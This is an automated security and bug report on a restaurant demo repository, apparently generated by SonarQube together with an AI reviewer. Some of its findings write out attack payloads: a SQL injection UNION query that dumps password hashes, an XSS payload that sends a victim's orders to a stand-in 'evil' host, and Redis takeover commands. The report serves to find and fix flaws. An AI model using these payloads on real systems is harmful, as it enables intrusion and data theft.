# Bugs in main

- **Repository:** Adithya-Sr/restaurant-demo
- **Last scan:** 2026-12-22T07:59:38.013Z
- **Report written:** 2026-12-22T13:12:37.708Z

## Summary

15 problems found: vulnerability 6, bug 8, flaky test 1. 3 of them need you.

| # | Type | Severity | Problem | Where | Status |
|---|---|---|---|---|---|
| 1 | Vulnerability | BLOCKER | SQL injection through the `city` query parameter on GET /api/addresses | `backend/src/routes/customer.ts:35` | The fix failed |
| 2 | Vulnerability | CRITICAL | Use full commit SHA hash for this dependency. | `.github/workflows/sonar.yml:40` | The fix failed |
| 3 | Vulnerability | CRITICAL | Make sure this weak hash algorithm is not used in a sensitive context here. | `backend/src/auth.ts:47` | The fix failed |
| 4 | Vulnerability | CRITICAL | Reflected XSS in the /api/restaurants/snippet HTML response | `backend/src/routes/restaurants.ts:86` | The fix failed |
| 5 | Vulnerability | MAJOR | Review this potentially hard-coded password. | `backend/src/seed/seed.ts:7` | The fix failed |
| 6 | Vulnerability | MAJOR | Redis is published on every host interface with no password | `docker-compose.yml:5` | The fix failed |
| 7 | Bug | MAJOR | Promises must be awaited, end with a call to .catch, end with a call to .then with a rejection handler or be explicitly marked as ignored with the `void` operator. | `backend/src/routes/restaurants.ts:42` | Needs you |
| 8 | Bug | MAJOR | Remove this conditional structure or edit its code blocks so that they're not all the same. | `backend/src/services/orders.ts:185` | Needs you |
| 9 | Bug | MAJOR | Add an explicit "type" attribute to this button. | `frontend/src/app/checkout/page.tsx:214` | The fix failed |
| 10 | Bug | MAJOR | Add an explicit "type" attribute to this button. | `frontend/src/app/orders/[id]/page.tsx:186` | The fix failed |
| 11 | Bug | MAJOR | Add an explicit "type" attribute to this button. | `frontend/src/app/owner/page.tsx:121` | The fix failed |
| 12 | Bug | MAJOR | Percentage coupons are rounded to a whole rupee instead of taking the exact share | `backend/src/services/pricing.ts:28` | The fix failed |
| 13 | Bug | MINOR | Delivery test asserts timing within 5 ms while polling every 5 ms, so it fails randomly (unconfirmed) | `backend/test/delivery.test.ts:23` | Needs you |
| 14 | Bug | MINOR | A page number past the last page shows "No restaurants match" and a broken pager | `frontend/src/components/ui.tsx:174` | The fix failed |
| 15 | Flaky test | not rated | "a percentage coupon takes the exact share off any cart" passes on some runs and fails on others | `backend/test/pricing.test.ts` | The fix failed |

## Details

### 1. SQL injection through the `city` query parameter on GET /api/addresses

- **Status:** The fix failed: check failed: npx tsc --noEmit
- **Type:** Vulnerability
- **Severity:** BLOCKER
- **Where:** `backend/src/routes/customer.ts:35`
- **Found by:** Tirion
- **Finding:** `code-bug-b1630b803f35`

```ts
     32 | 
     33 |   router.get('/addresses', (req, res) => {
     34 |     const { city } = req.query;
>    35 |     const cityFilter = city ? ` AND city = '${city}'` : '';
     36 |     res.json({ items: db.all(`SELECT ${ADDRESS_COLUMNS} FROM addresses WHERE user_id = ${userId(req)}${cityFilter} ORDER BY id`) });
     37 |   });
     38 | 
```

#### What's wrong

The handler reads `req.query.city` without validating it and pastes it into the SQL string: `` ` AND city = '${city}'` ``. It runs that string with `db.all` and binds no parameters. Any customer can therefore add their own SQL to the query.

#### When it happens

A signed-in customer requests `GET /api/addresses?city=x' UNION SELECT id, email, password_hash, phone, role, name, created_at FROM users--`. The response then lists every user's email and password hash as if they were addresses. A stray quote such as `?city='` makes the query fail with a 500.

#### Why it matters

Any customer account can read the whole database, including other users' emails, phone numbers, password hashes and addresses.

#### How to fix it

Validate the parameter and bind it:
```ts
const city = z.enum(CITIES).optional().parse(req.query.city);
const rows = city
  ? db.all(`SELECT ${ADDRESS_COLUMNS} FROM addresses WHERE user_id = ? AND city = ? ORDER BY id`, userId(req), city)
  : db.all(`SELECT ${ADDRESS_COLUMNS} FROM addresses WHERE user_id = ? ORDER BY id`, userId(req));
```

### 2. Use full commit SHA hash for this dependency.

- **Status:** The fix failed: network denied: git ls-remote --tags https://github.com/SonarSource/sonarqube-scan-action "v9*"
- **Type:** Vulnerability
- **Severity:** CRITICAL
- **Where:** `.github/workflows/sonar.yml:40`
- **Found by:** SonarQube Cloud, rule [`githubactions:S7637`](#rule-githubactionss7637), External GitHub Actions and workflows should be pinned to a commit hash
- **Finding:** `cve-980548188e73`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RQOuEQoGrBCTx6C

```yml
     37 |       # A failed test still fails the job, but the code is analysed either way.
     38 |       - name: Scan
     39 |         if: ${{ !cancelled() && steps.install.outcome == 'success' }}
>    40 |         uses: SonarSource/sonarqube-scan-action@v9
     41 |         env:
     42 |          SONAR_TOKEN: ${{ secrets.SONAR_TOKEN }}
     43 | 
```

#### What's wrong

Use full commit SHA hash for this dependency.

### 3. Make sure this weak hash algorithm is not used in a sensitive context here.

- **Status:** The fix failed: timed out after 30 min
- **Type:** Vulnerability
- **Severity:** CRITICAL
- **Where:** `backend/src/auth.ts:47`
- **Found by:** SonarQube Cloud, rule [`typescript:S4790`](#rule-typescripts4790), Weak hashing algorithms should not be used
- **Finding:** `cve-4dd133562c55`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RQAuEQoGrBCTx52

```ts
     44 |   return actual.toString('hex') === hash;
     45 | }
     46 | 
>    47 | const hashToken = (token: string) => createHash('sha1').update(token).digest('hex');
     48 | 
     49 | function readToken(req: Request): string | undefined {
     50 |   for (const part of (req.headers.cookie ?? '').split(';')) {
```

#### What's wrong

Make sure this weak hash algorithm is not used in a sensitive context here.

### 4. Reflected XSS in the /api/restaurants/snippet HTML response

- **Status:** The fix failed: check failed: npx tsc --noEmit
- **Type:** Vulnerability
- **Severity:** CRITICAL
- **Where:** `backend/src/routes/restaurants.ts:86`
- **Found by:** Tirion
- **Finding:** `code-bug-666190788ffd`

```ts
     83 |     const rows = db.all<{ id: number; name: string }>(`SELECT id, name FROM restaurants WHERE name LIKE ? ESCAPE '\\' ORDER BY name`, likePattern(term));
     84 |     res.type('html');
     85 |     if (!rows.length) {
>    86 |       res.send(`<p>No restaurants match <strong>${term}</strong></p>`);
     87 |       return;
     88 |     }
     89 |     res.send(`<ul>${rows.map((row) => `<li><a href="/restaurants/${row.id}">${row.name}</a></li>`).join('')}</ul>`);
```

#### What's wrong

The route returns `text/html` and puts the raw `search` query value into it (`<strong>${term}</strong>`) with no escaping. Restaurant names on line 89 are not escaped either. The API is on the same origin as the app and uses cookie sessions, so a script injected here runs with the victim's session.

#### When it happens

A victim opens `/api/restaurants/snippet?search=<img src=x onerror=fetch('/api/orders').then(r=>r.text()).then(t=>location='//evil/?'+encodeURIComponent(t))>`. Nothing matches, so the server sends the payload back as HTML and the script runs.

#### Why it matters

An attacker can take over a signed-in customer's or owner's session: read their orders and addresses, place or cancel orders, or edit menus.

#### How to fix it

HTML-escape every value inserted into the markup, or return JSON:
```ts
const esc = (s: string) => s.replace(/[&<>"']/g, c => `&#${c.charCodeAt(0)};`);
res.send(`<p>No restaurants match <strong>${esc(term)}</strong></p>`);
```

### 5. Review this potentially hard-coded password.

- **Status:** The fix failed: check failed: node node_modules/typescript/bin/tsc --noEmit -p .
- **Type:** Vulnerability
- **Severity:** MAJOR
- **Where:** `backend/src/seed/seed.ts:7`
- **Found by:** SonarQube Cloud, rule [`typescript:S2068`](#rule-typescripts2068), Credentials should not be hard-coded
- **Finding:** `cve-9675f4807e9e`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RP7uEQoGrBCTx5x

```ts
      4 | import { photo, RESTAURANTS, REVIEWS } from './data.js';
      5 | 
      6 | /** Shared password for the demo accounts. The README points here. */
>     7 | export const DEMO_PASSWORD = 'tiffin-demo';
      8 | export const DEMO_CUSTOMER = 'customer@example.com';
      9 | export const ownerEmail = (index: number) => `owner${index + 1}@example.com`;
     10 | 
```

#### What's wrong

Review this potentially hard-coded password.

### 6. Redis is published on every host interface with no password

- **Status:** The fix failed: timed out after 30 min
- **Type:** Vulnerability
- **Severity:** MAJOR
- **Where:** `docker-compose.yml:5`
- **Found by:** Tirion
- **Finding:** `code-bug-d8e971fea1be`

```yml
      2 |   redis:
      3 |     image: redis:8-alpine
      4 |     ports:
>     5 |       - "6379:6379"
      6 |     restart: unless-stopped
      7 | 
```

#### What's wrong

The `redis` service maps `"6379:6379"` and does not set a host IP. Docker therefore binds the port on 0.0.0.0, so it accepts connections from any network interface. The image runs with default settings, which means no `requirepass` and no ACLs. Docker's port publishing also writes its own iptables rules, which usually get around host firewalls such as ufw.

#### When it happens

Run `docker compose up` on a laptop on shared Wi-Fi, or on a cloud VM. Anyone who can reach the host can run `redis-cli -h <host>` and then `FLUSHALL`, `KEYS *`, or `CONFIG SET dir`/`dbfilename`. That last pair is a well-known way to write files and take over the host.

#### Why it matters

Anyone on the network can read and delete all data in Redis, and in many setups can go on to run code on the host.

#### How to fix it

Bind the port to loopback only (or don't publish it at all), and require a password:
```yaml
  redis:
    image: redis:8-alpine
    command: ["redis-server", "--requirepass", "${REDIS_PASSWORD}"]
    ports:
      - "127.0.0.1:6379:6379"
```

### 7. Promises must be awaited, end with a call to .catch, end with a call to .then with a rejection handler or be explicitly marked as ignored with the `void` operator.

- **Status:** Needs you: couldn't reproduce: the finding may be wrong
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `backend/src/routes/restaurants.ts:42`
- **Found by:** SonarQube Cloud, rule [`typescript:S9383`](#rule-typescripts9383), Promises should not be left unhandled
- **Proof:** couldn't reproduce: Tirion couldn't write a test that fails before the fix
- **Finding:** `cve-1f3c7d928fc5`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RP_uEQoGrBCTx51

```ts
     39 |       coupons: COUPONS.map(({ code, description }) => ({ code, description })),
     40 |     };
     41 |     try {
>    42 |       writeCache('meta', meta, META_CACHE_SECONDS);
     43 |     } catch (error) {
     44 |       console.error(error);
     45 |     }
```

#### What's wrong

Promises must be awaited, end with a call to .catch, end with a call to .then with a rejection handler or be explicitly marked as ignored with the `void` operator.

### 8. Remove this conditional structure or edit its code blocks so that they're not all the same.

- **Status:** Needs you: couldn't reproduce: the finding may be wrong
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `backend/src/services/orders.ts:185`
- **Found by:** SonarQube Cloud, rule [`typescript:S3923`](#rule-typescripts3923), All branches in a conditional structure should not have exactly the same implementation
- **Proof:** couldn't reproduce: Tirion couldn't write a test that fails before the fix
- **Finding:** `cve-eb927efc68ca`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RP9uEQoGrBCTx5y

```ts
    182 |         id, line.menuItemId, line.name, line.isVeg ? 1 : 0, line.price, line.quantity,
    183 |       );
    184 |     }
>   185 |     if (input.paymentMethod === 'cod') {
>   186 |       addEvent(db, id, 'placed', now);
>   187 |     } else {
>   188 |       addEvent(db, id, 'placed', now);
>   189 |     }
    190 |     return { id, created: true };
    191 |   });
    192 | }
```

#### What's wrong

Remove this conditional structure or edit its code blocks so that they're not all the same.

### 9. Add an explicit "type" attribute to this button.

- **Status:** The fix failed: check failed: npx tsc --noEmit
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `frontend/src/app/checkout/page.tsx:214`
- **Found by:** SonarQube Cloud, rule [`typescript:S9011`](#rule-typescripts9011), "\\<button>" elements should have a valid "type" attribute, explicitly set when associated with a "\\<form>"
- **Finding:** `cve-ce07bc451e89`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RQJuEQoGrBCTx59

```tsx
    211 |         <section aria-label="Order total" className="panel lg:sticky lg:top-24">
    212 |           <form onSubmit={applyCoupon} className="flex gap-2">
    213 |             <input key={coupon} name="coupon" aria-label="Coupon code" placeholder="Coupon code" maxLength={30} defaultValue={coupon} className="field min-w-0 uppercase placeholder:normal-case" />
>   214 |             <button className="btn">Apply</button>
    215 |           </form>
    216 |           {coupon && (
    217 |             <button className="link mt-2 text-sm" onClick={() => setCoupon('')}>
```

#### What's wrong

Add an explicit "type" attribute to this button.

### 10. Add an explicit "type" attribute to this button.

- **Status:** The fix failed: timed out after 30 min
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `frontend/src/app/orders/[id]/page.tsx:186`
- **Found by:** SonarQube Cloud, rule [`typescript:S9011`](#rule-typescripts9011), "\\<button>" elements should have a valid "type" attribute, explicitly set when associated with a "\\<form>"
- **Finding:** `cve-5b5d8080b67e`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RQHuEQoGrBCTx56

```tsx
    183 |           <textarea className="field mt-1 font-normal" rows={3} maxLength={500} value={comment} onChange={(event) => setComment(event.target.value)} />
    184 |         </label>
    185 |         <FormError error={error} />
>   186 |         <button className="btn btn-primary justify-self-start" disabled={busy || !rating}>
>   187 |           Post review
>   188 |         </button>
    189 |       </form>
    190 |     </section>
    191 |   );
```

#### What's wrong

Add an explicit "type" attribute to this button.

### 11. Add an explicit "type" attribute to this button.

- **Status:** The fix failed: network denied: npm ci --no-audit --no-fund --ignore-scripts
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `frontend/src/app/owner/page.tsx:121`
- **Found by:** SonarQube Cloud, rule [`typescript:S9011`](#rule-typescripts9011), "\\<button>" elements should have a valid "type" attribute, explicitly set when associated with a "\\<form>"
- **Finding:** `cve-b373c96e56d4`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RQGuEQoGrBCTx55

```tsx
    118 |         <TextField label="Delivery time (minutes)" name="deliveryMinutes" type="number" min={5} max={180} defaultValue={restaurant.deliveryMinutes} error={error?.fields.deliveryMinutes} />
    119 |         <div className="grid gap-3 sm:col-span-3">
    120 |           <FormError error={error} />
>   121 |           <button className="btn btn-primary justify-self-start" disabled={busy}>
>   122 |             Save settings
>   123 |           </button>
    124 |         </div>
    125 |       </form>
    126 |     </section>
```

#### What's wrong

Add an explicit "type" attribute to this button.

### 12. Percentage coupons are rounded to a whole rupee instead of taking the exact share

- **Status:** The fix failed: check failed: npx tsc --noEmit
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `backend/src/services/pricing.ts:28`
- **Found by:** Tirion
- **Finding:** `code-bug-7accf516a902`

```ts
     25 | }
     26 | 
     27 | export const rupees = (paise: number) => `₹${(paise / 100).toLocaleString('en-IN', { maximumFractionDigits: 2 })}`;
>    28 | 
     29 | const percentOf = (paise: number, percent: number) => Math.round((paise / 100) * (percent / 100)) * 100;
     30 | 
     31 | function cartSubtotal(lines: Quote['lines']): number {
```

#### What's wrong

`percentOf` converts paise to rupees, takes the percentage, rounds to a whole rupee and converts back: `Math.round((paise/100)*(percent/100))*100`. The discount can therefore be up to 50 paise off. The tax and total calculated from it are wrong too.

#### When it happens

With SAVE10 on a ₹155.00 cart (subtotal 15500 paise), 10% should be 1550 paise. The code computes round(15.5)*100 = 1600 paise. The pricing test that expects `Math.round(subtotal*10/100)` fails whenever its random cart gives a subtotal that is not a multiple of ₹10, which is why it looks flaky.

#### Why it matters

Customers get charged the wrong amount on many percentage-coupon orders, sometimes too much and sometimes too little.

#### How to fix it

`const percentOf = (paise: number, percent: number) => Math.round((paise * percent) / 100);`

### 13. Delivery test asserts timing within 5 ms while polling every 5 ms, so it fails randomly (unconfirmed)

- **Status:** Needs you: couldn't reproduce: the finding may be wrong
- **Type:** Bug
- **Severity:** MINOR
- **Where:** `backend/test/delivery.test.ts:23`
- **Found by:** Tirion
- **Proof:** couldn't reproduce: Tirion couldn't write a test that fails before the fix
- **Finding:** `code-bug-b32e5781250c`

```ts
     20 |   const readyAt = Date.now();
     21 |   while (getOrder(app.db, config, scope, order.id).status === 'ready') await sleep(5);
     22 |   const late = Date.now() - readyAt - config.pickupDelayMs;
>    23 |   assert.ok(late <= 5, `left ${late} ms late`);
     24 | });
     25 | 
```

#### What's wrong

The test checks the order status, sleeps 5 ms with `setTimeout`, and repeats until the status changes. It then asserts that the change was seen no more than 5 ms after pickup was due. Timer delays routinely run late, and the SQLite work inside `getOrder` takes time too. `readyAt` is also taken after the `changeStatus` calls, not at the moment the order became ready. Both effects make the measured delay larger than the real one.

#### When it happens

On a loaded CI runner, a single late 5 ms timer, or one slow poll iteration, makes `late` 6 ms or more and the assertion fails even though `advanceDeliveries` works correctly.

#### Why it matters

The CI job fails at random and gets ignored, which hides real regressions.

#### How to fix it

Use the test's controllable clock instead of real time. Advance it to `ready_at + pickupDelayMs` and assert that the status is `out_for_delivery`. Also check one millisecond earlier and assert that it is still `ready`.

### 14. A page number past the last page shows "No restaurants match" and a broken pager

- **Status:** The fix failed: check failed: node node_modules/typescript/bin/tsc --noEmit
- **Type:** Bug
- **Severity:** MINOR
- **Where:** `frontend/src/components/ui.tsx:174`
- **Found by:** Tirion
- **Finding:** `code-bug-cc1549cf7aeb`

```tsx
    171 | }
    172 | 
    173 | export function Pager({ page, pageSize, total, onPage }: { page: number; pageSize: number; total: number; onPage: (page: number) => void }) {
>   174 |   const pages = Math.ceil(total / pageSize);
    175 |   if (pages <= 1) return null;
    176 |   return (
    177 |     <nav aria-label="Pages" className="mt-6 flex items-center justify-center gap-4">
```

#### What's wrong

`Pager` takes the `page` from the response and works out `pages = ceil(total/pageSize)`. It never checks whether `page > pages`. The backend returns an empty `items` array with the real `total` when the page is past the end. `Discover` then shows the heading "N restaurants", the "No restaurants match" empty state (because `items.length === 0`), and a pager reading "Page 9 of 2". Next is disabled, and Previous only goes back one page at a time (to 8, then 7, and so on), each time to another empty page.

#### When it happens

Open a shared or bookmarked link such as `/?city=Pune&page=9` after the number of matching restaurants has dropped to 2 pages. Or edit the `page` value in the URL by hand.

#### Why it matters

The page contradicts itself: it says N restaurants exist but no restaurants match. The user has to click Previous many times or clear the filters to see any results.

#### How to fix it

Clamp the page in the UI. For example, in `Pager`, when `page > pages`, show a button that calls `onPage(pages)`. Or in `Discover`, when `data.page > pages`, call `update({ page: String(pages) })`. Also show the empty state only when `total === 0`.

### 15. "a percentage coupon takes the exact share off any cart" passes on some runs and fails on others

- **Status:** The fix failed: timed out after 30 min
- **Type:** Flaky test
- **Severity:** not rated
- **Where:** `backend/test/pricing.test.ts`
- **Found by:** Repeated test runs
- **Finding:** `flaky-test-278e7f442e4e`

#### What's wrong

With no code change, it passed 2 time(s) and failed 3 time(s).

#### How it failed

subtotal 95500

9600 !== 9550

#### Why it matters

A test like this hides real failures, and can fail a build that has nothing wrong with it.

## Fixed or no longer found

| Problem | Where | What happened |
|---|---|---|
| SQL injection through the `sort` parameter on GET /api/restaurants | `backend/src/routes/restaurants.ts:70` | Fixed, PR #29 merged |
| Fix this regular expression that is vulnerable to exponential backtracking, as it can lead to denial of service. | `backend/src/validation.ts:34` | Fixed, PR #29 merged |
| Stored XSS: review comments are rendered as raw HTML on the restaurant page | `frontend/src/app/restaurants/[id]/page.tsx:214` | Fixed, PR #29 merged |
| Omitting "--ignore-scripts" allows lifecycle scripts to run during package installation. | `.github/workflows/sonar.yml:25` | Fixed, PR #29 merged |
| Make sure that enabling CORS is safe here. | `backend/src/app.ts:21` | Fixed, PR #29 merged |
| Open redirect in /api/restaurants/:id/share via the `next` parameter | `backend/src/routes/restaurants.ts:96` | Fixed, PR #29 merged |
| Open redirect after sign-in: `destination()` can return a protocol-relative path like `//evil.com` | `frontend/src/lib/session.tsx:42` | Fixed, PR #29 merged |
| Provide a compare function that depends on "String.localeCompare", to reliably sort elements alphabetically. | `backend/src/routes/restaurants.ts:38` | Fixed, PR #29 merged |
| Consider using 'await' for the promise inside this 'try' or replace it with 'Promise.prototype.catch(...)' usage. | `backend/src/routes/restaurants.ts:41` | Fixed, PR #29 merged |
| Add an explicit "type" attribute to this button. | `frontend/src/app/owner/menu/page.tsx:176` | Fixed, PR #29 merged |
| Add an explicit "type" attribute to this button. | `frontend/src/components/address-form.tsx:50` | Fixed, PR #29 merged |
| Add an explicit "type" attribute to this button. | `frontend/src/components/auth-form.tsx:56` | Fixed, PR #29 merged |
| Add an explicit "type" attribute to this button. | `frontend/src/components/discover.tsx:69` | Fixed, PR #29 merged |
| "an order leaves for delivery as soon as pickup is due" passes on some runs and fails on others | `backend/test/delivery.test.ts` | Fixed, PR #29 merged |
| A form label must have accessible text. | `frontend/src/app/checkout/page.tsx:170` | Fixed, PR #29 merged |
| A form label must have accessible text. | `frontend/src/app/checkout/page.tsx:197` | Fixed, PR #29 merged |

## Cost and value

|  | Latest night | So far |
|---|---|---|
| Tirion cost | at least $11.98 | at least $11.98 |
| Tirion runs | 45, 4 without a cost line | 45, 4 without a cost line |
| Tirion time | 263 min | 263 min |
| Merged fixes | 16 | 16 |
| Cost per merged fix, with all its attempts | $0.29 | $0.29 |
| Cost of failed attempts | at least $5.29 | at least $5.29 |
| Cost of code reviews | $2.03 | $2.03 |
| Engineer hours saved (estimate) | 24.0 h | 24.0 h |
| Value of those hours (estimate) | $1440.00 | $1440.00 |
| Value to cost (estimate) | at most 120.2 to 1 | at most 120.2 to 1 |

Costs are what Tirion reported at the end of each run, in US dollars. 4 runs printed no cost, so the totals are lower than the real cost. **The value is an estimate from the settings, not a measurement:** each merged fix saves 1.5 hours of an engineer who costs $60.00 an hour (`HOURS_SAVED_PER_FIX`, `ENGINEER_HOURLY_COST`, `CURRENCY`).

## What was checked

- **SonarQube Cloud issues:** 19 open, of the types VULNERABILITY,BUG,CODE_SMELL. Line numbers are from Sonar's latest analysis.
- **SonarQube Cloud security hotspots:** 0 waiting for a review.
- **Tirion's review of the code:** has reviewed 60 of 60 source files. Its findings come from an AI, so confirm them before acting.
- **Flaky tests:** ran the tests 5 times and saw 2 with mixed results. One that rarely fails can be missed.
- **Port scan:** skipped, because SCAN_TARGET_HOST isn't set.

## Rules

What SonarQube Cloud says about each rule that is broken above.

### Rule githubactions:S7637

**External GitHub Actions and workflows should be pinned to a commit hash**

#### Why it matters

A branch or tag used to reference an external action or reusable workflow can be moved to different code without a change to your workflow. A
compromised dependency can then read available secrets or modify build artifacts. Pin the reference to the full commit SHA of a revision you have
reviewed.

#### How to fix it

For actions used in steps, the recommended fix is a workflow lockfile, described in the Workflow lockfile section below, which also covers
transitive dependencies and keeps your workflow files readable. The lockfile does not cover reusable workflows or Docker images. For reusable
workflows, or if you do not use a lockfile, replace the branch or tag after `@` with a full commit SHA from the upstream repository. Keep a
version comment so reviewers can recognize the intended release. For Docker images, use an image digest as described in the Docker references
section.

These snippets show a single workflow step from a third-party action. The SHA below identifies the `docker/setup-buildx-action` v3.11.1
release; it illustrates pinning rather than recommending a current version.

**Noncompliant code example**

```
- uses: docker/setup-buildx-action@v3.11.1 # Noncompliant: tags can move
```

**Compliant solution**

```
- uses: docker/setup-buildx-action@e468171a9de216ec08956ac3ada2f0791b6bd435 # v3.11.1
```

**Select and maintain the revision**

Verify that the SHA belongs to the intended upstream repository and corresponds to the release or reviewed commit. Use the full SHA, not a
shortened hash. For reusable workflows, keep the workflow path and pin its reference in the same way:
`owner/repo/.github/workflows/build.yml@<full-commit-sha>`.

A pin fixes the referenced revision; it does not establish that the code is safe or pin everything that code downloads. Review dependency behavior
and permissions, and update pins through reviewed changes when fixes or new releases are available. Dependency update tools can help keep the SHA and
version comment aligned.

**Workflow lockfile**

The recommended way to pin actions used in steps is a workflow lockfile, `.github/workflows/actions.lock`, which you generate with `gh actions-lock`. It lets you keep readable tags in your workflows. The lockfile
records the exact commit of each action, including indirect dependencies, and GitHub rejects the run if that commit is no longer reachable from the
recorded tag or branch.

The rule does not report a step-level `uses` reference when the lockfile locks it for that workflow. The lockfile only covers the
workflows you add to it, so add each workflow explicitly.

```
# .github/workflows/ci.yml
jobs:
  build:
    steps:
      - uses: octo-org/deploy-action@v3.1.0 # Compliant: locked in actions.lock
```

```
# .github/workflows/actions.lock
version: 'v0.0.3'
workflows:
    '.github/workflows/ci.yml':
        - 'octo-org/deploy-action@v3.1.0'
dependencies:
    'octo-org/deploy-action@v3.1.0':
        ref: 'v3.1.0'
        commit: 'sha1-<full commit SHA>'
```

The lockfile does not cover calls to reusable workflows, written as `jobs.<job_id>.uses`, or Docker images referenced with
`docker://`, so you still need to pin them as described above.

**Trust-policy exceptions**

By default, the rule does not report actions and reusable workflows from the analyzed repository’s own GitHub organization. Set the
`trustSameOrganization` parameter to `false` to disable that exception.

You can use the `trustedPrefixes` parameter to configure which reference prefixes (for example, another organization you own) are
trusted for GitHub Actions. Each prefix should end with `/` (e.g. `my-org/`) so that organizations sharing the same prefix are
not unintentionally trusted.

The default value for `trustedPrefixes` is `./,$/,actions/,github/`. Trusted references are not reported even when they use a
tag or branch that can move.

**Docker references**

Docker images are identified by image digests rather than Git commit SHAs. Use an immutable image digest for a reviewed image. The
`trustedDockerPrefixes` parameter configures Docker-specific trust exceptions; add your organization’s image prefix there only if that
exception matches your policy. Same-organization trust does not apply to Docker images.

### Rule typescript:S4790

**Weak hashing algorithms should not be used**

#### Why it matters

Cryptographic hash algorithms such as MD2, MD4, MD5, MD6, HAVAL-128, DSA (which uses SHA-1), RIPEMD, RIPEMD-128, RIPEMD-160, and SHA-1 are no
longer considered secure, because it is computationally feasible to find two different inputs that produce the same hash output — a collision. Message
authentication code (MAC) algorithms such as HMAC-MD5 or HMAC-SHA1 use these weak hash functions as building blocks and are likewise considered legacy
algorithms. When a weak hashing algorithm is used to protect sensitive data — such as storing passwords, generating security tokens, or verifying data
integrity — its weakness can be exploited to defeat that protection.

**What is the potential impact?**

**Breach of confidentiality**

When weak hashing is used for password storage or security tokens, an attacker who obtains the hashed values can recover the original data more
easily through brute force or precomputed (rainbow table) attacks.

**Data integrity compromise**

When weak hashing is used to verify the integrity of data or downloaded files, an attacker can craft a different input that produces the same hash,
allowing them to substitute malicious content without detection.

#### How to fix it

To hash passwords or other sensitive data, use a slow, memory-hard algorithm specifically designed for that purpose. In order of preference:
`Argon2`, `scrypt`, `bcrypt`, or `PBKDF2`. These algorithms make brute-force and rainbow-table attacks
computationally expensive.

For non-sensitive use cases such as data integrity or fingerprinting, use a modern cryptographic hash function such as `SHA-256`,
`SHA-512`, or `SHA-3`.

The following noncompliant example uses a weak hashing algorithm that is vulnerable to collision and preimage attacks.

**Noncompliant code example**

```
const crypto = require("crypto");

const hash = crypto.createHash('sha1'); // Noncompliant
```

**Compliant solution**

```
const crypto = require("crypto");

const hash = crypto.createHash('sha512');
```

#### About this rule

Using a weak hashing algorithm to protect sensitive data can compromise the security guarantees the hash is meant to provide.

### Rule typescript:S2068

**Credentials should not be hard-coded**

#### Why it matters

Hard-coding credentials in source code or binaries makes it easy for attackers to extract sensitive information, especially in distributed or
open-source applications. This practice exposes your application to significant security risks.

This rule flags instances of hard-coded credentials used in database and LDAP connections. It looks for hard-coded credentials in connection
strings, and for variable names that match any of the patterns from the provided list.

In the past, it has led to the following vulnerabilities:

- CVE-2019-13466
- CVE-2018-15389

#### How to fix it

Credentials should be stored in a configuration file that is not committed to the code repository, in a database, or managed by your cloud
provider’s secrets management service. If a password is exposed in the source code, it must be changed immediately.

**Code Examples**

**Noncompliant code example**

```
const mysql = require('mysql');

const connection = mysql.createConnection({
  host:'localhost',
  user: "admin",
  database: "project",
  password: "mypassword", // Noncompliant
  multipleStatements: true
});

connection.connect();
```

**Compliant solution**

```
const mysql = require('mysql');

const connection = mysql.createConnection({
  host: process.env.MYSQL_URL,
  user: process.env.MYSQL_USERNAME,
  password: process.env.MYSQL_PASSWORD,
  database: process.env.MYSQL_DATABASE
});
connection.connect();
```

### Rule typescript:S9383

**Promises should not be left unhandled**

#### Why it matters

A Promise represents the eventual result of an asynchronous operation. When a Promise is created but neither awaited, returned, nor given a
rejection handler, it is said to be "floating": nothing in the code observes whether it eventually resolves or rejects.

This is a frequent source of bugs:

- If the Promise rejects, nothing in the code reacts to the failure. The rejection escapes to the runtime’s global handler instead of the error
handling around the call site, so recovery, retries, and user-facing messages never run.
- Operations that were meant to happen in a specific order may instead run concurrently or out of order, because the code moved on before the
asynchronous operation completed. Code that depends on the result may then execute too early, using stale or default data.
- An array of Promises, such as the result of a `map()` call, is just as easy to leave unhandled as a single Promise, and is a common
way to accidentally launch several operations without ever finding out if any of them failed.

This rule applies to Promise-valued statements. Promises used where another type is expected, such as in a conditional or a spread, are covered by
S6544.

**What is the potential impact?**

An unhandled rejection is not contained to the operation that failed. Since Node.js 15, the default `--unhandled-rejections` mode is `throw`, which
raises the rejection as an uncaught exception and terminates the process unless an `unhandledRejection` hook is registered. A single
unobserved background task can therefore take down a server that was otherwise healthy.

#### How to fix it

Make sure every Promise-returning statement is handled in one of the following ways:

- `await` it.
- `return` it, so that the caller becomes responsible for handling it.
- Attach a rejection handler with `.catch()`, or pass a rejection handler as the second argument to `.then()`.
- If you are dealing with several Promises at once, combine them with `Promise.all()`, `Promise.allSettled()`,
`Promise.race()`, or `Promise.any()` before handling the result, instead of leaving an array of Promises unhandled.

If a Promise’s outcome genuinely does not matter and you want to make that explicit, use the `void` operator on the expression. This
documents that the Promise is intentionally left unobserved. Note that this does not make rejections disappear: it only silences this rule, so it
should be reserved for Promises that you know cannot practically reject, or that are otherwise covered by a global unhandled-rejection handler.

**Noncompliant code example**

```
function sendMetrics(payload) {
  fetch('/metrics', { method: 'POST', body: payload }); // Noncompliant: nothing handles a failed request
}
```

**Compliant solution**

```
async function sendMetrics(payload) {
  await fetch('/metrics', { method: 'POST', body: payload });
}
```

**Noncompliant code example**

```
function logAndForget() {
  fetchLogs().then(logs => storeLogs(logs)); // Noncompliant: no rejection handler
}
```

**Compliant solution**

```
function logAndForget() {
  fetchLogs()
    .then(logs => storeLogs(logs))
    .catch(error => reportError(error));
}
```

**Noncompliant code example**

```
function notifyAll(subscribers) {
